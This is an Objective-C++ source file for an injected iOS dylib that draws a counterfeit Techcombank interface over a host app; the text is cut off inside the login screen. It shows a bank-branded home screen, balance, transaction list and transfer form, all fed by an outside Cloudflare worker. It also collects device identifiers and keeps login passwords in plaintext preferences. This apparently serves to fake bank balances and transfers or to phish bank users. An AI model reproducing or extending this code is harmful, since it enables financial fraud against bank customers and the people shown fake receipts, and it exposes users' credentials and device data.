// language: Objective-C++, file: ApiBridgeHook.mm, target: iOS arm64 (injected dylib)
#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <CoreGraphics/CoreGraphics.h>
#import <Security/Security.h>
#import <CommonCrypto/CommonHMAC.h>
#include <sys/utsname.h>
#include <math.h>
#include <stdint.h>

#ifndef SIGNING_SECRET_VALUE
#define SIGNING_SECRET_VALUE "REPLACE_WITH_YOUR_SIGNING_SECRET"
#endif

static NSString *const kWorkerBaseURL = @"https://key-gate.mbinhle.workers.dev";
static NSString *const kSigningSecret = @SIGNING_SECRET_VALUE;

static NSString *const kPrefUser = @"ApiBridge_SavedUser";
static NSString *const kPrefPass = @"ApiBridge_SavedPass";
static NSString *const kKeychainService = @"com.keygate.device.identity";
static NSString *const kKeychainAccount = @"persistent_udid_v1";

static NSString *g_activeUser = nil;
static NSString *g_fullName   = @"";
static NSString *g_accNumber  = @"";
static double    g_balance    = 0;
static NSArray<NSDictionary *> *g_txList = @[];
static BOOL      g_unlocked   = NO;

static NSString *hmac_sha256_hex(NSString *secret, NSString *message) {
    NSData *keyData = [secret dataUsingEncoding:NSUTF8StringEncoding];
    NSData *msgData = [message dataUsingEncoding:NSUTF8StringEncoding];
    if (!keyData || !msgData) return @"";
    uint8_t digest[CC_SHA256_DIGEST_LENGTH];
    CCHmac(kCCHmacAlgSHA256, keyData.bytes, keyData.length, msgData.bytes, msgData.length, digest);
    NSMutableString *hex = [NSMutableString stringWithCapacity:CC_SHA256_DIGEST_LENGTH * 2];
    for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++) {
        [hex appendFormat:@"%02x", digest[i]];
    }
    return hex;
}

static NSString *get_persistent_device_udid(void) {
    NSDictionary *query = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecAttrService: kKeychainService,
        (__bridge id)kSecAttrAccount: kKeychainAccount,
        (__bridge id)kSecReturnData: @YES,
        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitOne
    };
    CFTypeRef result = NULL;
    if (SecItemCopyMatching((__bridge CFDictionaryRef)query, &result) == errSecSuccess && result != NULL) {
        NSData *data = (__bridge_transfer NSData *)result;
        NSString *saved = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
        if (saved.length >= 16) return saved;
    }

    NSString *idfv = [[[UIDevice currentDevice] identifierForVendor] UUIDString];
    NSString *freshId = (idfv.length > 0) ? idfv : [[NSUUID UUID] UUIDString];
    NSData *valData = [freshId dataUsingEncoding:NSUTF8StringEncoding];

    NSDictionary *addQuery = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecAttrService: kKeychainService,
        (__bridge id)kSecAttrAccount: kKeychainAccount,
        (__bridge id)kSecAttrAccessible: (__bridge id)kSecAttrAccessibleAfterFirstUnlock,
        (__bridge id)kSecValueData: valData
    };
    SecItemDelete((__bridge CFDictionaryRef)addQuery);
    SecItemAdd((__bridge CFDictionaryRef)addQuery, NULL);
    return freshId;
}

static NSString *get_hardware_model(void) {
    struct utsname systemInfo;
    if (uname(&systemInfo) == 0) {
        return [NSString stringWithCString:systemInfo.machine encoding:NSUTF8StringEncoding] ?: @"iPhone";
    }
    return [[UIDevice currentDevice] model] ?: @"iPhone";
}

static NSDictionary *collect_device_telemetry(void) {
    UIDevice *dev = [UIDevice currentDevice];
    NSString *udid = get_persistent_device_udid() ?: @"";
    NSString *idfv = [[dev identifierForVendor] UUIDString] ?: @"";
    NSString *model = get_hardware_model() ?: @"";
    NSString *iosVer = dev.systemVersion ?: @"";
    NSString *devName = dev.name ?: @"";
    NSString *bundleId = [[NSBundle mainBundle] bundleIdentifier] ?: @"";
    NSString *appVer = [[[NSBundle mainBundle] infoDictionary] objectForKey:@"CFBundleShortVersionString"] ?: @"";
    CGRect bounds = [UIScreen mainScreen].bounds;
    CGFloat scale = [UIScreen mainScreen].scale;
    NSString *screenStr = [NSString stringWithFormat:@"%.0fx%.0f@%.0fx", bounds.size.width, bounds.size.height, scale];
    NSString *locale = [[NSLocale currentLocale] localeIdentifier] ?: @"";

    return @{
        @"udid": udid,
        @"device_id": udid,
        @"idfv": idfv,
        @"device_model": model,
        @"ios_version": iosVer,
        @"device_name": devName,
        @"bundle_id": bundleId,
        @"app_version": appVer,
        @"screen": screenStr,
        @"locale": locale
    };
}

static NSString *format_vnd(double amount) {
    NSNumberFormatter *fmt = [[NSNumberFormatter alloc] init];
    fmt.numberStyle = NSNumberFormatterDecimalStyle;
    fmt.groupingSeparator = @".";
    fmt.decimalSeparator = @",";
    fmt.maximumFractionDigits = 0;
    NSString *s = [fmt stringFromNumber:@(llround(amount))] ?: @"0";
    return [NSString stringWithFormat:@"%@ đ", s];
}

static NSString *format_ts(double ms) {
    if (ms <= 0) return @"";
    NSDate *d = [NSDate dateWithTimeIntervalSince1970:(ms / 1000.0)];
    NSDateFormatter *df = [[NSDateFormatter alloc] init];
    df.locale = [NSLocale localeWithLocaleIdentifier:@"vi_VN"];
    df.dateFormat = @"HH:mm • dd/MM/yyyy";
    return [df stringFromDate:d];
}

static UIViewController *top_vc(void) {
    UIWindow *keyWin = nil;
    for (UIScene *s in [UIApplication sharedApplication].connectedScenes) {
        if (s.activationState == UISceneActivationStateForegroundActive &&
            [s isKindOfClass:[UIWindowScene class]]) {
            for (UIWindow *w in ((UIWindowScene *)s).windows) {
                if (w.isKeyWindow) { keyWin = w; break; }
            }
        }
        if (keyWin) break;
    }
    UIViewController *vc = keyWin.rootViewController;
    while (vc.presentedViewController) vc = vc.presentedViewController;
    return vc;
}

static void post_signed_worker(NSString *path,
                               NSDictionary *payload,
                               void (^completion)(BOOL ok, NSDictionary *json, NSString *errMsg)) {
    NSURL *url = [NSURL URLWithString:[kWorkerBaseURL stringByAppendingString:path]];
    if (!url) {
        if (completion) completion(NO, nil, @"URL không hợp lệ");
        return;
    }

    NSData *bodyData = [NSJSONSerialization dataWithJSONObject:(payload ?: @{}) options:0 error:nil];
    NSString *rawBody = bodyData ? [[NSString alloc] initWithData:bodyData encoding:NSUTF8StringEncoding] : @"{}";
    if (!rawBody) rawBody = @"{}";

    uint64_t nowMs = (uint64_t)llround([[NSDate date] timeIntervalSince1970] * 1000.0);
    NSString *ts = [NSString stringWithFormat:@"%llu", nowMs];
    NSString *nonce = [[[NSUUID UUID] UUIDString] stringByReplacingOccurrencesOfString:@"-" withString:@""];
    NSString *sig = hmac_sha256_hex(kSigningSecret, [NSString stringWithFormat:@"%@.%@.%@", ts, nonce, rawBody]);

    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    req.HTTPMethod = @"POST";
    req.timeoutInterval = 10.0;
    [req setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
    [req setValue:ts forHTTPHeaderField:@"X-Timestamp"];
    [req setValue:nonce forHTTPHeaderField:@"X-Nonce"];
    [req setValue:sig forHTTPHeaderField:@"X-Signature"];
    req.HTTPBody = bodyData;

    [[[NSURLSession sharedSession] dataTaskWithRequest:req
                                     completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
        (void)resp;
        if (err || !data) {
            dispatch_async(dispatch_get_main_queue(), ^{
                if (completion) completion(NO, nil, @"Không kết nối được máy chủ");
            });
            return;
        }
        id parsed = [NSJSONSerialization JSONObjectWithData:data options:0 error:nil];
        NSDictionary *dict = [parsed isKindOfClass:[NSDictionary class]] ? (NSDictionary *)parsed : nil;
        BOOL ok = dict && [dict[@"ok"] boolValue];
        NSString *reason = dict[@"reason"] ? [NSString stringWithFormat:@"%@", dict[@"reason"]] : @"Xác thực thất bại";
        dispatch_async(dispatch_get_main_queue(), ^{
            if (completion) completion(ok, dict, reason);
        });
    }] resume];
}

static void apply_session_json(NSDictionary *json, NSString *fallbackUser) {
    g_activeUser = [json[@"username"] isKindOfClass:[NSString class]] ? json[@"username"] : fallbackUser;
    g_fullName   = [json[@"full_name"] isKindOfClass:[NSString class]] ? json[@"full_name"] : @"";
    g_accNumber  = [json[@"account_number"] isKindOfClass:[NSString class]] ? json[@"account_number"] : @"";
    g_balance    = [json[@"balance"] doubleValue];
    id txs = json[@"transactions"];
    g_txList     = [txs isKindOfClass:[NSArray class]] ? (NSArray *)txs : @[];
    g_unlocked   = YES;
}

@interface TcbBankHomeVC : UIViewController <UITableViewDataSource, UITableViewDelegate>
@property (nonatomic, strong) UILabel *holderLabel;
@property (nonatomic, strong) UILabel *accNoLabel;
@property (nonatomic, strong) UILabel *balanceLabel;
@property (nonatomic, strong) UITableView *txTable;
@property (nonatomic, assign) BOOL balanceHidden;
@end

@interface TcbTransferVC : UIViewController
@property (nonatomic, strong) UITextField *partyField;
@property (nonatomic, strong) UITextField *bankField;
@property (nonatomic, strong) UITextField *accField;
@property (nonatomic, strong) UITextField *amountField;
@property (nonatomic, strong) UITextField *descField;
@property (nonatomic, strong) UILabel *statusLabel;
@property (nonatomic, strong) UIButton *sendBtn;
@property (nonatomic, copy) void (^onTransferred)(void);
@end

@implementation TcbTransferVC
- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor colorWithRed:0.05 green:0.07 blue:0.12 alpha:1.0];

    UIScrollView *scroll = [[UIScrollView alloc] init];
    scroll.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:scroll];

    UIView *content = [[UIView alloc] init];
    content.translatesAutoresizingMaskIntoConstraints = NO;
    [scroll addSubview:content];

    UILabel *hdr = [[UILabel alloc] init];
    hdr.translatesAutoresizingMaskIntoConstraints = NO;
    hdr.text = @"Chuyển tiền";
    hdr.textColor = [UIColor whiteColor];
    hdr.font = [UIFont boldSystemFontOfSize:22.0];
    [content addSubview:hdr];

    UIButton *closeBtn = [UIButton buttonWithType:UIButtonTypeSystem];
    closeBtn.translatesAutoresizingMaskIntoConstraints = NO;
    [closeBtn setTitle:@"Đóng" forState:UIControlStateNormal];
    [closeBtn setTitleColor:[UIColor colorWithRed:0.98 green:0.45 blue:0.55 alpha:1.0] forState:UIControlStateNormal];
    closeBtn.titleLabel.font = [UIFont boldSystemFontOfSize:15.0];
    [closeBtn addTarget:self action:@selector(onClose) forControlEvents:UIControlEventTouchUpInside];
    [content addSubview:closeBtn];

    UILabel *srcCard = [[UILabel alloc] init];
    srcCard.translatesAutoresizingMaskIntoConstraints = NO;
    srcCard.text = [NSString stringWithFormat:@"Nguồn chuyển: %@ • %@", g_accNumber.length ? g_accNumber : @"Tài khoản thanh toán", format_vnd(g_balance)];
    srcCard.textColor = [UIColor colorWithWhite:0.75 alpha:1.0];
    srcCard.font = [UIFont systemFontOfSize:13.0];
    [content addSubview:srcCard];

    self.partyField = [self makeInput:@"Tên người nhận (VD: NGUYEN VAN B)" kbType:UIKeyboardTypeDefault];
    self.bankField = [self makeInput:@"Ngân hàng (VD: TECHCOMBANK, VIETCOMBANK)" kbType:UIKeyboardTypeDefault];
    self.accField = [self makeInput:@"Số tài khoản nhận" kbType:UIKeyboardTypeNumberPad];
    self.amountField = [self makeInput:@"Số tiền chuyển (VNĐ)" kbType:UIKeyboardTypeNumberPad];
    self.descField = [self makeInput:@"Nội dung chuyển tiền" kbType:UIKeyboardTypeDefault];

    for (UITextField *tf in @[self.partyField, self.bankField, self.accField, self.amountField, self.descField]) {
        [content addSubview:tf];
    }

    self.statusLabel = [[UILabel alloc] init];
    self.statusLabel.translatesAutoresizingMaskIntoConstraints = NO;
    self.statusLabel.textColor = [UIColor colorWithRed:0.98 green:0.44 blue:0.47 alpha:1.0];
    self.statusLabel.font = [UIFont systemFontOfSize:13.0];
    self.statusLabel.numberOfLines = 0;
    [content addSubview:self.statusLabel];

    self.sendBtn = [UIButton buttonWithType:UIButtonTypeSystem];
    self.sendBtn.translatesAutoresizingMaskIntoConstraints = NO;
    [self.sendBtn setTitle:@"Xác nhận chuyển tiền" forState:UIControlStateNormal];
    [self.sendBtn setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
    self.sendBtn.titleLabel.font = [UIFont boldSystemFontOfSize:16.0];
    self.sendBtn.backgroundColor = [UIColor colorWithRed:0.88 green:0.11 blue:0.28 alpha:1.0];
    self.sendBtn.layer.cornerRadius = 14.0;
    [self.sendBtn addTarget:self action:@selector(onSend) forControlEvents:UIControlEventTouchUpInside];
    [content addSubview:self.sendBtn];

    [NSLayoutConstraint activateConstraints:@[
        [scroll.topAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.topAnchor],
        [scroll.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor],
        [scroll.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor],
        [scroll.bottomAnchor constraintEqualToAnchor:self.view.bottomAnchor],

        [content.topAnchor constraintEqualToAnchor:scroll.topAnchor],
        [content.leadingAnchor constraintEqualToAnchor:scroll.leadingAnchor],
        [content.trailingAnchor constraintEqualToAnchor:scroll.trailingAnchor],
        [content.bottomAnchor constraintEqualToAnchor:scroll.bottomAnchor constant:-28],
        [content.widthAnchor constraintEqualToAnchor:scroll.widthAnchor],

        [hdr.topAnchor constraintEqualToAnchor:content.topAnchor constant:16],
        [hdr.leadingAnchor constraintEqualToAnchor:content.leadingAnchor constant:18],

        [closeBtn.centerYAnchor constraintEqualToAnchor:hdr.centerYAnchor],
        [closeBtn.trailingAnchor constraintEqualToAnchor:content.trailingAnchor constant:-18],

        [srcCard.topAnchor constraintEqualToAnchor:hdr.bottomAnchor constant:8],
        [srcCard.leadingAnchor constraintEqualToAnchor:content.leadingAnchor constant:18],
        [srcCard.trailingAnchor constraintEqualToAnchor:content.trailingAnchor constant:-18],

        [self.partyField.topAnchor constraintEqualToAnchor:srcCard.bottomAnchor constant:18],
        [self.partyField.leadingAnchor constraintEqualToAnchor:content.leadingAnchor constant:18],
        [self.partyField.trailingAnchor constraintEqualToAnchor:content.trailingAnchor constant:-18],
        [self.partyField.heightAnchor constraintEqualToConstant:48],

        [self.bankField.topAnchor constraintEqualToAnchor:self.partyField.bottomAnchor constant:12],
        [self.bankField.leadingAnchor constraintEqualToAnchor:content.leadingAnchor constant:18],
        [self.bankField.trailingAnchor constraintEqualToAnchor:content.trailingAnchor constant:-18],
        [self.bankField.heightAnchor constraintEqualToConstant:48],

        [self.accField.topAnchor constraintEqualToAnchor:self.bankField.bottomAnchor constant:12],
        [self.accField.leadingAnchor constraintEqualToAnchor:content.leadingAnchor constant:18],
        [self.accField.trailingAnchor constraintEqualToAnchor:content.trailingAnchor constant:-18],
        [self.accField.heightAnchor constraintEqualToConstant:48],

        [self.amountField.topAnchor constraintEqualToAnchor:self.accField.bottomAnchor constant:12],
        [self.amountField.leadingAnchor constraintEqualToAnchor:content.leadingAnchor constant:18],
        [self.amountField.trailingAnchor constraintEqualToAnchor:content.trailingAnchor constant:-18],
        [self.amountField.heightAnchor constraintEqualToConstant:48],

        [self.descField.topAnchor constraintEqualToAnchor:self.amountField.bottomAnchor constant:12],
        [self.descField.leadingAnchor constraintEqualToAnchor:content.leadingAnchor constant:18],
        [self.descField.trailingAnchor constraintEqualToAnchor:content.trailingAnchor constant:-18],
        [self.descField.heightAnchor constraintEqualToConstant:48],

        [self.statusLabel.topAnchor constraintEqualToAnchor:self.descField.bottomAnchor constant:12],
        [self.statusLabel.leadingAnchor constraintEqualToAnchor:content.leadingAnchor constant:18],
        [self.statusLabel.trailingAnchor constraintEqualToAnchor:content.trailingAnchor constant:-18],

        [self.sendBtn.topAnchor constraintEqualToAnchor:self.statusLabel.bottomAnchor constant:14],
        [self.sendBtn.leadingAnchor constraintEqualToAnchor:content.leadingAnchor constant:18],
        [self.sendBtn.trailingAnchor constraintEqualToAnchor:content.trailingAnchor constant:-18],
        [self.sendBtn.heightAnchor constraintEqualToConstant:50],
        [self.sendBtn.bottomAnchor constraintEqualToAnchor:content.bottomAnchor]
    ]];
}

- (UITextField *)makeInput:(NSString *)ph kbType:(UIKeyboardType)kb {
    UITextField *tf = [[UITextField alloc] init];
    tf.translatesAutoresizingMaskIntoConstraints = NO;
    tf.backgroundColor = [UIColor colorWithRed:0.10 green:0.14 blue:0.23 alpha:1.0];
    tf.textColor = [UIColor whiteColor];
    tf.keyboardType = kb;
    tf.attributedPlaceholder = [[NSAttributedString alloc] initWithString:ph attributes:@{NSForegroundColorAttributeName: [UIColor colorWithWhite:0.52 alpha:1.0]}];
    tf.layer.cornerRadius = 12.0;
    tf.layer.borderWidth = 1.0;
    tf.layer.borderColor = [UIColor colorWithWhite:1.0 alpha:0.12].CGColor;
    tf.leftView = [[UIView alloc] initWithFrame:CGRectMake(0, 0, 14, 48)];
    tf.leftViewMode = UITextFieldViewModeAlways;
    return tf;
}

- (void)onClose {
    [self dismissViewControllerAnimated:YES completion:nil];
}

- (void)onSend {
    [self.view endEditing:YES];
    double amt = [self.amountField.text doubleValue];
    if (amt <= 0) {
        self.statusLabel.text = @"Vui lòng nhập số tiền hợp lệ";
        return;
    }
    self.sendBtn.enabled = NO;
    self.statusLabel.textColor = [UIColor colorWithWhite:0.75 alpha:1.0];
    self.statusLabel.text = @"Đang xử lý chuyển tiền...";

    NSDictionary *payload = @{
        @"username": g_activeUser ?: @"",
        @"amount": @(amt),
        @"counterparty_name": self.partyField.text.length ? self.partyField.text : @"NGUOI NHAN",
        @"counterparty_bank": self.bankField.text.length ? self.bankField.text : @"TCB",
        @"counterparty_account": self.accField.text ?: @"",
        @"description": self.descField.text.length ? self.descField.text : @"Chuyen tien"
    };

    post_signed_worker(@"/account/transfer", payload, ^(BOOL ok, NSDictionary *json, NSString *errMsg) {
        self.sendBtn.enabled = YES;
        if (ok && json) {
            g_balance = [json[@"balance"] doubleValue];
            id txs = json[@"transactions"];
            if ([txs isKindOfClass:[NSArray class]]) g_txList = (NSArray *)txs;
            if (self.onTransferred) self.onTransferred();
            [self dismissViewControllerAnimated:YES completion:nil];
        } else {
            self.statusLabel.textColor = [UIColor colorWithRed:0.98 green:0.44 blue:0.47 alpha:1.0];
            self.statusLabel.text = errMsg;
        }
    });
}
@end

@implementation TcbBankHomeVC
- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor colorWithRed:0.04 green:0.06 blue:0.11 alpha:1.0];

    UILabel *brandTitle = [[UILabel alloc] init];
    brandTitle.translatesAutoresizingMaskIntoConstraints = NO;
    brandTitle.text = @"TECHCOMBANK";
    brandTitle.textColor = [UIColor whiteColor];
    brandTitle.font = [UIFont boldSystemFontOfSize:19.0];
    [self.view addSubview:brandTitle];

    UIButton *refreshBtn = [UIButton buttonWithType:UIButtonTypeSystem];
    refreshBtn.translatesAutoresizingMaskIntoConstraints = NO;
    [refreshBtn setTitle:@"↻ Làm mới" forState:UIControlStateNormal];
    [refreshBtn setTitleColor:[UIColor colorWithWhite:0.85 alpha:1.0] forState:UIControlStateNormal];
    refreshBtn.titleLabel.font = [UIFont systemFontOfSize:14.0 weight:UIFontWeightSemibold];
    [refreshBtn addTarget:self action:@selector(syncAccountInfo) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:refreshBtn];

    UIView *card = [[UIView alloc] init];
    card.translatesAutoresizingMaskIntoConstraints = NO;
    card.backgroundColor = [UIColor colorWithRed:0.62 green:0.06 blue:0.16 alpha:1.0];
    card.layer.cornerRadius = 20.0;
    [self.view addSubview:card];

    self.holderLabel = [[UILabel alloc] init];
    self.holderLabel.translatesAutoresizingMaskIntoConstraints = NO;
    self.holderLabel.text = g_fullName.length ? g_fullName.uppercaseString : @"TÀI KHOẢN THANH TOÁN";
    self.holderLabel.textColor = [UIColor colorWithWhite:0.95 alpha:1.0];
    self.holderLabel.font = [UIFont boldSystemFontOfSize:14.0];
    [card addSubview:self.holderLabel];

    self.accNoLabel = [[UILabel alloc] init];
    self.accNoLabel.translatesAutoresizingMaskIntoConstraints = NO;
    self.accNoLabel.text = g_accNumber.length ? [NSString stringWithFormat:@"STK: %@", g_accNumber] : @"STK: ••••••••";
    self.accNoLabel.textColor = [UIColor colorWithWhite:0.85 alpha:1.0];
    self.accNoLabel.font = [UIFont systemFontOfSize:13.0 weight:UIFontWeightMedium];
    [card addSubview:self.accNoLabel];

    self.balanceLabel = [[UILabel alloc] init];
    self.balanceLabel.translatesAutoresizingMaskIntoConstraints = NO;
    self.balanceLabel.text = format_vnd(g_balance);
    self.balanceLabel.textColor = [UIColor whiteColor];
    self.balanceLabel.font = [UIFont boldSystemFontOfSize:26.0];
    [card addSubview:self.balanceLabel];

    UIButton *eyeBtn = [UIButton buttonWithType:UIButtonTypeSystem];
    eyeBtn.translatesAutoresizingMaskIntoConstraints = NO;
    [eyeBtn setTitle:@"Ẩn/Hiện" forState:UIControlStateNormal];
    [eyeBtn setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
    eyeBtn.titleLabel.font = [UIFont systemFontOfSize:12.0 weight:UIFontWeightBold];
    eyeBtn.backgroundColor = [UIColor colorWithWhite:0.0 alpha:0.25];
    eyeBtn.layer.cornerRadius = 8.0;
    [eyeBtn addTarget:self action:@selector(toggleHideBalance) forControlEvents:UIControlEventTouchUpInside];
    [card addSubview:eyeBtn];

    UIButton *transferBtn = [UIButton buttonWithType:UIButtonTypeSystem];
    transferBtn.translatesAutoresizingMaskIntoConstraints = NO;
    [transferBtn setTitle:@"Chuyển tiền" forState:UIControlStateNormal];
    [transferBtn setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
    transferBtn.titleLabel.font = [UIFont boldSystemFontOfSize:15.0];
    transferBtn.backgroundColor = [UIColor colorWithRed:0.88 green:0.11 blue:0.28 alpha:1.0];
    transferBtn.layer.cornerRadius = 14.0;
    [transferBtn addTarget:self action:@selector(openTransfer) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:transferBtn];

    UILabel *txHdr = [[UILabel alloc] init];
    txHdr.translatesAutoresizingMaskIntoConstraints = NO;
    txHdr.text = @"Biến động số dư";
    txHdr.textColor = [UIColor whiteColor];
    txHdr.font = [UIFont boldSystemFontOfSize:16.0];
    [self.view addSubview:txHdr];

    self.txTable = [[UITableView alloc] initWithFrame:CGRectMake(0, 0, 0, 0) style:UITableViewStylePlain];
    self.txTable.translatesAutoresizingMaskIntoConstraints = NO;
    self.txTable.backgroundColor = [UIColor clearColor];
    self.txTable.separatorColor = [UIColor colorWithWhite:1.0 alpha:0.08];
    self.txTable.dataSource = self;
    self.txTable.delegate = self;
    [self.view addSubview:self.txTable];

    [NSLayoutConstraint activateConstraints:@[
        [brandTitle.topAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.topAnchor constant:12],
        [brandTitle.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:18],

        [refreshBtn.centerYAnchor constraintEqualToAnchor:brandTitle.centerYAnchor],
        [refreshBtn.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-18],

        [card.topAnchor constraintEqualToAnchor:brandTitle.bottomAnchor constant:14],
        [card.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:18],
        [card.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-18],

        [self.holderLabel.topAnchor constraintEqualToAnchor:card.topAnchor constant:16],
        [self.holderLabel.leadingAnchor constraintEqualToAnchor:card.leadingAnchor constant:16],

        [self.accNoLabel.topAnchor constraintEqualToAnchor:self.holderLabel.bottomAnchor constant:3],
        [self.accNoLabel.leadingAnchor constraintEqualToAnchor:card.leadingAnchor constant:16],

        [self.balanceLabel.topAnchor constraintEqualToAnchor:self.accNoLabel.bottomAnchor constant:14],
        [self.balanceLabel.leadingAnchor constraintEqualToAnchor:card.leadingAnchor constant:16],
        [self.balanceLabel.bottomAnchor constraintEqualToAnchor:card.bottomAnchor constant:-16],

        [eyeBtn.trailingAnchor constraintEqualToAnchor:card.trailingAnchor constant:-16],
        [eyeBtn.bottomAnchor constraintEqualToAnchor:card.bottomAnchor constant:-16],
        [eyeBtn.widthAnchor constraintEqualToConstant:72],
        [eyeBtn.heightAnchor constraintEqualToConstant:30],

        [transferBtn.topAnchor constraintEqualToAnchor:card.bottomAnchor constant:14],
        [transferBtn.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:18],
        [transferBtn.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-18],
        [transferBtn.heightAnchor constraintEqualToConstant:48],

        [txHdr.topAnchor constraintEqualToAnchor:transferBtn.bottomAnchor constant:18],
        [txHdr.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:18],

        [self.txTable.topAnchor constraintEqualToAnchor:txHdr.bottomAnchor constant:8],
        [self.txTable.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:18],
        [self.txTable.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-18],
        [self.txTable.bottomAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.bottomAnchor constant:-12]
    ]];
}

- (void)reloadUI {
    self.holderLabel.text = g_fullName.length ? g_fullName.uppercaseString : @"TÀI KHOẢN THANH TOÁN";
    self.accNoLabel.text = g_accNumber.length ? [NSString stringWithFormat:@"STK: %@", g_accNumber] : @"STK: ••••••••";
    self.balanceLabel.text = self.balanceHidden ? @"•••••••• đ" : format_vnd(g_balance);
    [self.txTable reloadData];
}

- (void)toggleHideBalance {
    self.balanceHidden = !self.balanceHidden;
    [self reloadUI];
}

- (void)syncAccountInfo {
    if (!g_activeUser.length) return;
    post_signed_worker(@"/account/info", @{ @"username": g_activeUser }, ^(BOOL ok, NSDictionary *json, NSString *errMsg) {
        (void)errMsg;
        if (ok && json) {
            apply_session_json(json, g_activeUser);
            [self reloadUI];
        }
    });
}

- (void)openTransfer {
    TcbTransferVC *tvc = [[TcbTransferVC alloc] init];
    tvc.modalPresentationStyle = UIModalPresentationFullScreen;
    __weak typeof(self) wself = self;
    tvc.onTransferred = ^{
        [wself reloadUI];
    };
    [self presentViewController:tvc animated:YES completion:nil];
}

- (NSInteger)tableView:(UITableView *)tableView numberOfRowsInSection:(NSInteger)section {
    (void)tableView; (void)section;
    return (NSInteger)g_txList.count;
}

- (UITableViewCell *)tableView:(UITableView *)tableView cellForRowAtIndexPath:(NSIndexPath *)indexPath {
    UITableViewCell *cell = [tableView dequeueReusableCellWithIdentifier:@"TxCell"];
    if (!cell) {
        cell = [[UITableViewCell alloc] initWithStyle:UITableViewCellStyleSubtitle reuseIdentifier:@"TxCell"];
        cell.backgroundColor = [UIColor clearColor];
        cell.selectionStyle = UITableViewCellSelectionStyleNone;
        cell.textLabel.textColor = [UIColor whiteColor];
        cell.textLabel.font = [UIFont boldSystemFontOfSize:13.5];
        cell.detailTextLabel.textColor = [UIColor colorWithWhite:0.65 alpha:1.0];
        cell.detailTextLabel.font = [UIFont systemFontOfSize:12.0];
    }
    NSDictionary *tx = g_txList[(NSUInteger)indexPath.row];
    BOOL isOut = ![@"+" isEqualToString:tx[@"direction"]];
    double amt = [tx[@"amount"] doubleValue];
    NSString *party = [tx[@"counterparty_name"] isKindOfClass:[NSString class]] ? tx[@"counterparty_name"] : @"";
    NSString *desc = [tx[@"description"] isKindOfClass:[NSString class]] ? tx[@"description"] : @"";
    NSString *tsStr = format_ts([tx[@"timestamp"] doubleValue]);

    cell.textLabel.text = [NSString stringWithFormat:@"%@ • %@", party, desc];
    cell.detailTextLabel.text = tsStr;

    UILabel *amtLbl = [[UILabel alloc] initWithFrame:CGRectMake(0, 0, 125, 28)];
    amtLbl.textAlignment = NSTextAlignmentRight;
    amtLbl.font = [UIFont boldSystemFontOfSize:13.5];
    amtLbl.textColor = isOut ? [UIColor colorWithRed:0.98 green:0.44 blue:0.47 alpha:1.0]
                           : [UIColor colorWithRed:0.20 green:0.83 blue:0.60 alpha:1.0];
    amtLbl.text = [NSString stringWithFormat:@"%@%@", isOut ? @"-" : @"+", format_vnd(amt)];
    cell.accessoryView = amtLbl;
    return cell;
}

- (CGFloat)tableView:(UITableView *)tableView heightForRowAtIndexPath:(NSIndexPath *)indexPath {
    (void)tableView; (void)indexPath;
    return 56.0;
}
@end

@interface BridgeGateVC : UIViewController
@property (nonatomic, strong) UITextField *userField;
@property (nonatomic, strong) UITextField *passField;
@property (nonatomic, strong) UILabel *errLabel;
@property (nonatomic, strong) UIButton *submitBtn;
@end

@implementation BridgeGateVC
- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor colorWithRed:0.04 green:0.06 blue:0.12 alpha:0.97];

    UITapGestureRecognizer *tap = [[UITapGestureRecognizer alloc] initWithTarget:self action:@selector(dismissKb)];
    tap.cancelsTouchesInView = NO;
    [self.view addGestureRecognizer:tap];

    UIView *card = [[UIView alloc] init];
    card.translatesAutoresizingMaskIntoConstraints = NO;
    card.backgroundColor = [UIColor colorWithRed:0.09 green:0.13 blue:0.22 alpha:1.0];
    card.layer.cornerRadius = 20.0;
    card.layer.borderWidth = 1.0;
    card.layer.borderColor = [UIColor colorWithWhite:1.0 alpha:0.12].CGColor;
    [self.view addSubview:card];

    UILabel *title = [[UILabel alloc] init];
    title.translatesAutoresizingMaskIntoConstraints = NO;
    title.text = @"Đăng Nhập";
    title.textColor = [UIColor whiteColor];
    title.font = [UIFont boldSystemFontOfSize:20.0];
    title.textAlignment = NSTextAlignmentCenter;
    [card addSubview:title];

    self.userField = [self makeField:@"Tên đăng nhập" secure:NO];
    self.userField.text = [[NSUserDefaults standardUserDefaults] stringForKey:kPrefUser] ?: @"";
    [card addSubview:self.userField];

    self.passField = [self makeField:@"Mật khẩu" secure:YES];
    self.passField.text = [[NSUserDefaults standardUserDefaults] stringForKey:kPrefPass] ?: @"";
    [card addSubview:self.passField];

    self.errLabel = [[UILabel alloc] init];
    self.errLabel.translatesAutoresizingMaskIntoConstraints = NO;
